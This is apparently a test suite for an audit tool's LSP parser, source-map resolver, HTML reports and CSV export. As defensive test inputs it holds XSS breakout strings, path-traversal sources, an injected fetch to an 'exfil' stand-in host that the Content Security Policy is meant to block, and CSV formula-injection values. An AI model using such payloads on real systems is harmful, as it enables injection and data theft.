import { expect, spyOn, test } from "bun:test";
import { mkdtemp, readFile, rm, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath, pathToFileURL } from "node:url";
import { chromium, type Page } from "playwright-core";
import { buildComplianceCsv } from "../src/compliance.ts";
import { parseContractBoundary } from "../src/contract.ts";
import { createLspStreamParser, encodeLspMessage, type LspMessage } from "../src/lsp.ts";
import { generatePlaygroundHtml } from "../src/playground.ts";
import { generateAuditReportHtml } from "../src/report-html.ts";
import {
  parseInlineSourceMap,
  resolveStackSourceHint,
  type SourceMapV3,
} from "../src/source-attribution.ts";
import type { KikuOracleReport, OracleViolation } from "../src/types.ts";

const validMessage: LspMessage = { jsonrpc: "2.0", id: 2, method: "initialize", params: { text: "日本語" } };
const validFrame = encodeLspMessage(validMessage);
const contentHeader = (length: number | string) => Buffer.from(`Content-Length: ${length}\r\n\r\n`);

test("LSP discards an unfinished over-limit header and recovers across a split delimiter", () => {
  const messages: LspMessage[] = [];
  const feed = createLspStreamParser((message) => messages.push(message));
  const extraHeader = ("X-Extra: " + "x".repeat(1024) + "\r\n").repeat(16);
  feed(Buffer.from(`Content-Length: 2\r\n${extraHeader}`));
  feed(Buffer.from("\r"));
  feed(Buffer.concat([Buffer.from("\n{}"), validFrame.subarray(0, 17)]));
  feed(validFrame.subarray(17));
  expect(messages).toEqual([validMessage]);
});

test("LSP accepts a header at 16 KiB and discards one byte beyond it", () => {
  const messages: LspMessage[] = [];
  const feed = createLspStreamParser((message) => messages.push(message));
  const start = "Content-Length: 2\r\nX-Padding: ";
  for (const length of [16 * 1024, 16 * 1024 + 1]) {
    feed(Buffer.from(start + "x".repeat(length - start.length) + "\r\n\r\n{}"));
  }
  expect(messages).toEqual([{} as LspMessage]);
});

test.each([
  ["after the cutoff", "", 16 * 1024 + 128, 2],
  ["straddling the cutoff", "", 16 * 1024 - 8, 2],
  ["duplicated after the cutoff", "Content-Length: 2\r\n", 16 * 1024 + 128, 1],
] as const)("LSP drains an oversized header's body with Content-Length %s", (_label, prefix, lengthOffset, length) => {
  const received: LspMessage[] = [];
  const feed = createLspStreamParser((message) => received.push(message));
  const expected = Array.from({ length: 5 }, (_, index) => ({ ...validMessage, id: index + 10 }));
  const padding = "X-Padding: ";
  const fields = prefix + padding + "x".repeat(lengthOffset - prefix.length - padding.length - 2) + "\r\n";
  const rejectedFrame = Buffer.concat([Buffer.from(fields), contentHeader(length), Buffer.from("{}")]);
  const boundary = 16 * 1024 + 1;
  feed(rejectedFrame.subarray(0, boundary));
  feed(Buffer.concat([rejectedFrame.subarray(boundary), ...expected.map(encodeLspMessage)]));
  expect(received).toEqual(expected);
});

test("LSP drains a fragmented oversized frame without parsing its payload or losing the next frame", () => {
  const messages: LspMessage[] = [];
  const feed = createLspStreamParser((message) => messages.push(message));
  const body = Buffer.alloc(16 * 1024 * 1024 + 1, 0x20);
  body.write("{}", body.length - 2);
  feed(contentHeader(body.length));
  feed(body.subarray(0, 1024));
  feed(Buffer.concat([body.subarray(1024), validFrame]));
  expect(messages).toEqual([validMessage]);
});

test("LSP accepts a body of exactly 16 MiB", () => {
  const messages: LspMessage[] = [];
  const feed = createLspStreamParser((message) => messages.push(message));
  const body = Buffer.alloc(16 * 1024 * 1024, 0x20);
  body.write("{}", body.length - 2);
  feed(contentHeader(body.length));
  feed(body);
  expect(messages).toEqual([{} as LspMessage]);
});

test.each(["-2", "2.0", "+2", "NaN", "9007199254740993"])("LSP rejects Content-Length %s and resumes", (length) => {
  const messages: LspMessage[] = [];
  const feed = createLspStreamParser((message) => messages.push(message));
  feed(Buffer.concat([contentHeader(length), validFrame]));
  expect(messages).toEqual([validMessage]);
});

test.each(["SIGINT", "SIGTERM", "stdout error"])("LSP stdio resolves cleanly on %s", async (event) => {
  const lsp = new URL("../src/lsp.ts", import.meta.url).href;
  const trigger = event === "stdout error"
    ? 'process.stdout.emit("error", new Error("closed output"))'
    : `process.emit(${JSON.stringify(event)})`;
  const source = `
    const { startLspStdioServer } = await import(${JSON.stringify(lsp)});
    setTimeout(() => { ${trigger}; }, 10);
    await startLspStdioServer();
    console.error("server resolved");
  `;
  const child = Bun.spawn([process.execPath, "--no-env-file", "-e", source], {
    stdin: "pipe", stdout: "ignore", stderr: "pipe", timeout: 2500, killSignal: "SIGKILL",
  });
  try {
    const [code, stderr] = await Promise.all([child.exited, new Response(child.stderr).text()]);
    expect({ code, stderr }).toEqual({ code: 0, stderr: "server resolved\n" });
  } finally {
    child.stdin.end();
  }
});

test("Node LSP CLI exits after a broken stdout pipe with stdin still open", async () => {
  const cli = fileURLToPath(new URL("../dist/cli.js", import.meta.url));
  const child = Bun.spawn(["node", cli, "lsp"], {
    stdin: "pipe", stdout: "pipe", stderr: "pipe", timeout: 2500, killSignal: "SIGKILL",
  });
  try {
    await child.stdout.cancel();
    child.stdin.write(validFrame);
    await child.stdin.flush();
    const [code, stderr] = await Promise.all([child.exited, new Response(child.stderr).text()]);
    expect({ code, stderr }).toEqual({ code: 0, stderr: "" });
  } finally {
    child.stdin.end();
  }
});

const map: SourceMapV3 = { version: 3, sources: ["widget.tsx"], mappings: "AAAA" };
const inlineMap = (text: string) => `data:application/json;base64,${Buffer.from(text).toString("base64")}`;

test("inline base64 source maps enforce the 5 MiB boundary before decoding", () => {
  const limit = 5 * 1024 * 1024;
  const json = JSON.stringify(map);
  expect(parseInlineSourceMap(inlineMap(json.padEnd(limit)))).toEqual(map);
  const oversized = inlineMap(json.padEnd(limit + 1));
  const from = spyOn(Buffer, "from");
  try {
    const parsed = parseInlineSourceMap(oversized);
    const calls: readonly (readonly unknown[])[] = from.mock.calls;
    const attempted = calls.some(([value, encoding]) =>
      typeof value === "string" && value.length > limit && encoding === "base64"
    );
    expect({ parsed, attempted }).toEqual({ parsed: null, attempted: false });
  } finally {
    from.mockRestore();
  }
});

test("percent-encoded source maps enforce the decoded byte limit", () => {
  const json = JSON.stringify({ ...map, sources: ["画".repeat(2 * 1024 * 1024)] });
  expect(parseInlineSourceMap(`data:application/json,${encodeURIComponent(json)}`) === null).toBe(true);
});

const stack = "stack:https://local.test/assets/bundle.js:1:1";
function resolveMap(sourceMap: SourceMapV3, stackHint = stack) {
  return resolveStackSourceHint(stackHint, {
    rootCtx: { roots: ["/workspace/project"] },
    allowedOrigins: new Set(["https://local.test"]),
    mapCache: new Map(),
    fetchModule: async () => ({ text: "", sourceMapHeader: inlineMap(JSON.stringify(sourceMap)) }),
  });
}

test.each([
  "widget\0.tsx",
  "/workspace/project/../outside.tsx",
  "https://local.test/assets/%2e%2e/%2e%2e/outside.tsx",
  "file:///workspace/project/%252e%252e/outside.tsx",
  "file:///workspace/project/name%3f/../../outside.tsx",
  "custom:widget.tsx",
  "https://[broken/widget.tsx",
])("stack attribution falls back when a map source is unsafe (%j)", async (source) => {
  expect(await resolveMap({ ...map, sources: [source] })).toBe("assets/bundle.js");
});

test.each([
  ["/assets/index.js", "../../src/App.tsx"],
  ["/assets/js/index.js", "../../../src/App.tsx"],
])("stack attribution resolves a build source map based at %s", async (module, source) => {
  expect(await resolveMap({ ...map, sources: [source] }, `stack:https://local.test${module}:1:1`)).toBe("src/App.tsx:1");
});

test.each([
  ["../../../outside.tsx", "packages/ui/Button.tsx"],
  ["%252e%252e/%252e%252e/%252e%252e/outside.tsx", "packages/ui/Button.tsx"],
  ["../shared/Icon.tsx", "packages/shared/Icon.tsx:1"],
])("stack attribution bounds relative /@fs/ sources (%s)", async (source, expected) => {
  const hint = "stack:https://local.test/@fs/workspace/project/packages/ui/Button.tsx:1:1";
  expect(await resolveMap({ ...map, sources: [source] }, hint)).toBe(expected);
});

test("stack attribution preserves a parent-relative source inside the root and tolerates malformed sourceRoot", async () => {
  expect(await resolveMap({ ...map, sources: ["../src/widget.tsx"] })).toBe("src/widget.tsx:1");
  const malformed = { ...map, sourceRoot: 42 } as unknown as SourceMapV3;
  expect(await resolveMap(malformed)).toBe("assets/bundle.js");
});

test("stack attribution issues no map requests for malformed or non-HTTP(S) URLs", async () => {
  const requested: string[] = [];
  for (const hint of ["stack:ftp://local.test/widget.tsx:1:1", "stack:https://[broken/widget.tsx:1:1", stack]) {
    await resolveStackSourceHint(hint, {
      rootCtx: { roots: ["/workspace/project"] },
      allowedOrigins: new Set(["https://local.test", "ftp://local.test"]),
      mapCache: new Map(),
      fetchModule: async (url) => {
        requested.push(url);
        return { text: "", sourceMapHeader: "file:///outside.map" };
      },
    });
  }
  expect(requested).toEqual(["https://local.test/assets/bundle.js"]);
});

test("CI guards every shared matrix run against skips and checks generated inventories", async () => {
  const yaml = await readFile(new URL("../.github/workflows/ci.yml", import.meta.url), "utf8");
  const { jobs } = Bun.YAML.parse(yaml) as { jobs: Record<string, { steps: { run?: string }[] }> };
  const commands = (job: string) => jobs[job]!.steps.flatMap(({ run }) => run ? [run] : []);
  expect(commands("verify")).toContain("bun run scripts/audit/invariants-summary.ts --check");
  expect(commands("verify")).toContain("bun run scripts/sync-catalog.ts --check");
  const gate = "bun run scripts/audit/verify-zero-skips.ts";
  const cross = commands("cross-engine").filter((cmd) => cmd.includes(".test.ts"));
  expect(cross).toHaveLength(2);
  expect(cross.every((cmd) => cmd.startsWith(`CI_ALL_ENGINES=1 ${gate} `))).toBe(true);
  const shared = commands("xplat-native").find((cmd) => cmd.includes("tests/r3-cross-platform.test.ts"));
  expect(shared?.startsWith(`${gate} `)).toBe(true);
  expect(shared?.match(/tests\/\S+\.test\.ts/g)).toHaveLength(7);
});

const hostile = `" data-breakout="yes"><img id="injected" src=x></style></script><script>throw new Error("injected")</script>&'`;
const screenshot = "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR4nGMQ13X+DwACbQGH9E2oMAAAAABJRU5ErkJggg==";
const finding: OracleViolation = {
  id: "sample", invariantId: "computed-contrast-aa", code: "COMPUTED_CONTRAST_FAIL",
  viewport: "640x480", severity: "error", statePath: ["initial"],
  target: { selector: hostile, role: null, textPreview: null, sourceHint: null, classes: [] },
  measured: {}, occurrences: 1,
  fixHint: { cause: hostile, suggestedActions: [] },
};
const runtimeReport: KikuOracleReport = {
  schemaVersion: "1.0", url: "file:///sample.html", mode: "route", durationMs: 1, partial: false,
  summary: {
    passed: false, errorCount: 1, warningCount: 0, widgetsDiscovered: 0, manifestWidgetsExpected: null,
    statesExplored: 1, suppressedCount: 0, skippedComplexBackgroundCount: 0,
  },
  violations: [finding],
};
const contract = await parseContractBoundary({
  contractInput: {
    extends: "minimal",
    roles: { 'probe</StYlE><script>throw new Error("style breakout")</script>': {
      base: ["p-4"], ownedProperties: [],
    } },
  },
});

const documents = [
  ["report", generateAuditReportHtml({
    title: hostile, contract, runtimeReport,
    screenshotsByViolationId: { sample: `data:image/png;base64,${screenshot}` },
  }).html],
  ["playground", generatePlaygroundHtml(contract, { title: hostile }).html],
] as const;

async function withOfflinePage(
  html: string,
  check: (page: Page, evidence: { errors: string[]; requests: string[] }) => Promise<void>
) {
  const dir = await mkdtemp(join(tmpdir(), "kiku-offline-csp-"));
  try {
    const file = join(dir, "document.html");
    await writeFile(file, html);
    const browser = await chromium.launch({ headless: true });
    try {
      const page = await browser.newPage({ acceptDownloads: true, colorScheme: "light" });
      page.setDefaultTimeout(4000);
      const errors: string[] = [];
      const requests: string[] = [];
      page.on("pageerror", (error) => errors.push(error.message));
      await page.route("https://example.invalid/**", (route) => {
        requests.push(route.request().url());
        return route.abort();
      });
      await page.addInitScript(() => {
        const violations: string[] = [];
        document.addEventListener("securitypolicyviolation", (e) => violations.push(e.effectiveDirective));
        document.addEventListener("DOMContentLoaded", () => {
          document.documentElement.dataset.cspViolations = JSON.stringify(violations);
        });
        document.addEventListener("securitypolicyviolation", () => {
          if (document.documentElement) document.documentElement.dataset.cspViolations = JSON.stringify(violations);
        });
        Object.defineProperty(navigator, "clipboard", {
          value: { writeText: async (text: string) => { document.documentElement.dataset.clipboard = text; } },
        });
      });
      await page.goto(pathToFileURL(file).href);
      await check(page, { errors, requests });
    } finally {
      await browser.close();
    }
  } finally {
    await rm(dir, { recursive: true, force: true });
  }
}

for (const [kind, html] of documents) {
  test(`${kind} handles hostile text and CSS while its offline interactions remain functional`, async () => {
    await withOfflinePage(html, async (page, { errors, requests }) => {
      expect(await page.title()).toBe(hostile);
      expect(await page.locator("#injected,[data-breakout]").count()).toBe(0);
      expect(await page.locator("script").count()).toBe(kind === "report" ? 2 : 1);
      const root = page.locator("html");
      if (kind === "report") {
        expect(await root.evaluate((el) => el.matches(".dark,[data-theme=dark]"))).toBe(false);
        await page.getByRole("button", { name: "Toggle Theme" }).click();
        expect(await root.evaluate((el) => el.matches(".dark,[data-theme=dark]"))).toBe(true);
        const copy = page.getByRole("button", { name: "Copy AI Fix Prompt" });
        const prompt = await copy.getAttribute("data-copy");
        expect(prompt).toContain(hostile);
        await copy.click();
        expect(await root.getAttribute("data-clipboard")).toBe(prompt);
        const csv = page.getByRole("button", { name: "Download Compliance CSV" });
        const csvText = await csv.getAttribute("data-csv");
        const [csvDownload] = await Promise.all([page.waitForEvent("download", { timeout: 4000 }), csv.click()]);
        expect(csvDownload.suggestedFilename()).toBe("kiku-compliance-report.csv");
        expect(await readFile(await csvDownload.path(), "utf8")).toBe(csvText ?? "");
        const canvas = page.locator("canvas[data-png]");
        expect(await canvas.getAttribute("aria-label")).toContain(hostile);
        expect(await canvas.evaluate((el: HTMLCanvasElement) => Array.from(el.getContext("2d")!.getImageData(0, 0, 1, 1).data)))
          .toEqual([23, 45, 67, 255]);
        const [pngDownload] = await Promise.all([
          page.waitForEvent("download", { timeout: 4000 }),
          page.getByRole("button", { name: "Download Evidence PNG" }).click(),
        ]);
        expect(pngDownload.suggestedFilename()).toBe("kiku-evidence-sample.png");
        expect((await readFile(await pngDownload.path())).toString("base64")).toBe(screenshot);
      } else {
        await page.getByRole("button", { name: "Theme: dark" }).click();
        expect(await root.getAttribute("data-theme")).toBe("dark");
        await page.getByRole("tab", { name: "Layers" }).press("ArrowRight");
        expect(await page.getByRole("tab", { name: "Accordion" }).getAttribute("aria-selected")).toBe("true");
        const accordion = page.getByRole("button", { name: "Zero Tailwind?" });
        await accordion.press("Enter");
        expect(await accordion.getAttribute("aria-expanded")).toBe("true");
        expect(await page.getByText("Standalone contract CSS output.").isVisible()).toBe(true);
      }
      expect({ errors, requests, violations: await root.getAttribute("data-csp-violations") })
        .toEqual({ errors: [], requests: [], violations: "[]" });
    });
  }, 12000);

  test(`${kind} CSP blocks external image and fetch before either can reach the network`, async () => {
    const injected = html.replace("</body>", `
      <img src="https://example.invalid/x.png" alt="">
      <script>fetch("https://example.invalid/exfil").catch(() => {});</script>
      </body>`);
    await withOfflinePage(injected, async (page, { errors, requests }) => {
      const encoded = await page.locator("html").getAttribute("data-csp-violations");
      expect({ violations: JSON.parse(encoded ?? "null")?.sort(), errors, requests })
        .toEqual({ violations: ["connect-src", "img-src"], errors: [], requests: [] });
    });
  }, 12000);
}

test("compliance CSV escapes leading formula characters, spaces, controls and multiline values", () => {
  const cases = [
    ["=cmd|snippet", "'=cmd|snippet"], ["+1", "'+1"], ["-2", "'-2"], ["@SUM(A1)", "'@SUM(A1)"],
    ["\tdata", "'\tdata"], ["\rdata", "\"'\rdata\""],
    ["  =1", "'  =1"], ["  +1", "'  +1"], ["  -1", "'  -1"], ["  @A1", "'  @A1"],
    ['="one",\nsecond', "\"'=\"\"one\"\",\nsecond\""], ['text\n"line",more', '"text\n""line"",more"'],
  ] as const;
  const [header] = buildComplianceCsv([], []).split("\n");
  for (const [raw, safe] of cases) {
    const csv = buildComplianceCsv([], [{ violation: { ...finding, fixHint: { ...finding.fixHint, cause: raw } } }]);
    expect(csv.slice(header!.length + 1)).toEndWith(`,${safe}\n`);
  }
});
